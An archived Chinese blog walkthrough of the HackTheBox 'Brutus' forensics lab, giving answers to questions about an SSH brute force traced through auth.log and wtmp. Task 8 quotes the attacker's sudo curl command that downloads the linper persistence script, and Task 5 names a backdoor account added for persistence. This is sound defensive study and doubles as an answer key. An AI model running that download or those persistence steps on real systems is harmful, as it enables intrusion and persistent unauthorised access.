---
title: Sherlocks - Brutus
author: Z3n1th
blog_name: Z3n1th Blog
blog_url: https://z3n1th1.com/
source_url: https://z3n1th1.com/2025/01/sherlocks-brutus
published_at: '2025-01-04'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- HackTheBox
- Sherlocks
summary: Z3n1th blog
license: 版权归原作者所有
content_hash: sha256:e2d1ce90a132ecaf571f3317638b46d275108e160507e9db876e51b041e39ad9
---

> **原文标题**：Sherlocks - Brutus
> **作者 / 博客**：Z3n1th（[Z3n1th Blog](https://z3n1th1.com/)）
> **原文链接**：<https://z3n1th1.com/2025/01/sherlocks-brutus>
> **发布日期**：2025-01-04 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# Sherlock Scenario

```
In this very easy Sherlock, you will familiarize yourself with Unix auth.log and wtmp logs. We'll explore a scenario where a Confluence server was brute-forced via its SSH service. After gaining access to the server, the attacker performed additional activities, which we can track using auth.log. Although auth.log is primarily used for brute-force analysis, we will delve into the full potential of this artifact in our investigation, including aspects of privilege escalation, persistence, and even some visibility into command execution.
```

## Task 1

`Analyzing the auth.log, can you identify the IP address used by the attacker to carry out a brute force attack?`

这直接看 `log` 里面的就行

![image.png](./images/01.webp)

答案是 `65.2.161.68`

## Task 2

`The brute force attempts were successful, and the attacker gained access to an account on the server. What is the username of this account?`

直接搜 `login` 就可以看到

![image.png](./images/02.webp)

## Task 3

`Can you identify the timestamp when the attacker manually logged in to the server to carry out their objectives?`

在 `log` 文件里面没看到,然后估计是要去 `wtmp` 文件里面找, `utmpdump` 工具是 `Linux` 和类 `unix` 系统中的一个实用程序,用于读取和解码二进制文件,如 `utmp`、`WTMP`、`BTMP`。这些文件记录登录尝试、登录用户和系统事件,如重启和关闭。

```bash
┌──(z3n1th㉿CTF)-[~/Desktop/1]
└─$ utmpdump wtmp > 1.txt
Utmp dump of wtmp
```

然后回到题干继续去查看,其实也就是去查看 `root` 用户登录的时间就可以了(这里还得看一个黑客登录的 `ip` 就行)

![image.png](./images/03.webp)

![image.png](./images/04.webp)

## Task 4

`SSH login sessions are tracked and assigned a session number upon login. What is the session number assigned to the attacker's session for the user account from Question 2?`

`37`,直接搜就有了

![image.png](./images/05.webp)

## Task 5

`The attacker added a new user as part of their persistence strategy on the server and gave this new user account higher privileges. What is the name of this account?`

`cyberjunkie`

![image.png](./images/06.webp)

## Task 6

`What is the MITRE ATT&CK sub-technique ID used for persistence?`

`T1136.001`,这个直接在这个[网站](https://attack.mitre.org/matrices/enterprise/)找,然后看日志发现其实就是 `groupadd` 添加了用户组和 `useradd` 添加了用户然后添加到 `sudo` 组进行的权限维持,这里得找到 `Sub-techniques` 才有答案

![image.png](./images/07.webp)

## Task 7

`How long did the attacker's first SSH session last based on the previously confirmed authentication time and session ending within the auth.log? (seconds)`

`279`, 对比登录和退出的时间然后转换成秒就行 `06:32:45-06:37:24` (开始时间在 `wtmp` 中有)

![image.png](./images/08.webp)

## Task 8

`The attacker logged into their backdoor account and utilized their higher privileges to download a script. What is the full command executed using sudo?`

`/usr/bin/curl https://raw.githubusercontent.com/montysecurity/linper/main/linper.sh`

日志里面就有不赘述了
